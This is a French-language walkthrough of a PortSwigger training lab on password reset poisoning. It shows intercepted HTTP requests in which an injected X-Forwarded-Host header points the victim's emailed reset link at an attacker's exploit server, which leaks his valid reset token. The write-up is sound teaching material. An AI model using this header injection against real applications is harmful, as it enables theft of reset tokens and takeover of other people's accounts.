---
icon: key
---

# Empoisonnement du reset de mot de passe via un middleware

### Password reset poisoning via middleware

{% embed url="https://portswigger.net/web-security/authentication/other-mechanisms/lab-password-reset-poisoning-via-middleware" %}

Ce laboratoire est vulnérable à une attaque de **password reset poisoning**.\
L’utilisateur **carlos** clique systématiquement sur les liens contenus dans les emails qu’il reçoit.

Objectif final : **accéder au compte de carlos**.

* Identifiants valides :
  * `wiener:peter`
* Les emails envoyés à notre compte sont consultables via le **client mail du serveur d’exploit**.

<figure><img src="../../.gitbook/assets/{4CE0147A-0D97-4DAB-B34A-7FDDF6143B04}.png" alt=""><figcaption></figcaption></figure>

La fonctionnalité de réinitialisation de mot de passe est accessible et permet de saisir un nom d’utilisateur.

<figure><img src="../../.gitbook/assets/{ECAF0892-E022-4D7A-95DF-E26517ED2C46}.png" alt=""><figcaption></figcaption></figure>

Lorsque l’on initie une demande de reset avec notre propre compte (`wiener`), un email est envoyé contenant un lien de ce type :

{% code overflow="wrap" %}
```bash
https://0a45005104c7f2228168b62400a90036.web-security-academy.net/forgot-password?temp-forgot-password-token=wadsb5f13habt0byz2ifrf68srpga96p
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{8D7779ED-8D23-4812-879E-C97A2942A343}.png" alt=""><figcaption></figcaption></figure>

Ce lien redirige vers une page permettant de définir un nouveau mot de passe à l’aide d’un **token temporaire**.

<figure><img src="../../.gitbook/assets/{0586464B-2D04-473F-A6F1-BC69D274F120}.png" alt=""><figcaption></figcaption></figure>

**Test de manipulation via Burp Suite**

En interceptant la requête de reset de mot de passe avec **Burp Suite**, on ajoute l’en-tête HTTP suivant :

```http
X-Forwarded-Host: test.com

username=wiener
```

L’email reçu contient toujours le token valide, mais **l’URL pointe désormais vers `test.com`**.

<figure><img src="../../.gitbook/assets/{ED3E5A92-52AD-4FED-A12C-6D0F0A04F762}.png" alt=""><figcaption></figcaption></figure>

Cela indique que l’application **fait confiance à l’en-tête `X-Forwarded-Host`** pour générer le lien de reset.

```http
X-Forwarded-Host: exploit-0af100e80420f2c381b0b5a301a8008c.exploit-server.net

username=carlos
```

**Exploitation sur la victime**

On répète l’attaque, cette fois en ciblant **carlos** et en utilisant l’URL du **serveur d’exploit**

Un email est envoyé à carlos contenant un lien de reset **hébergé sur notre serveur d’exploit**, avec un **token valide** :

```bash
/forgot-password?temp-forgot-password-token=r5jf8u0c48zh54pgoqx8jol619pboi3i
```

<figure><img src="../../.gitbook/assets/{DD9322C2-94F4-4206-B541-2FAF5EEBE2E0}.png" alt=""><figcaption></figcaption></figure>
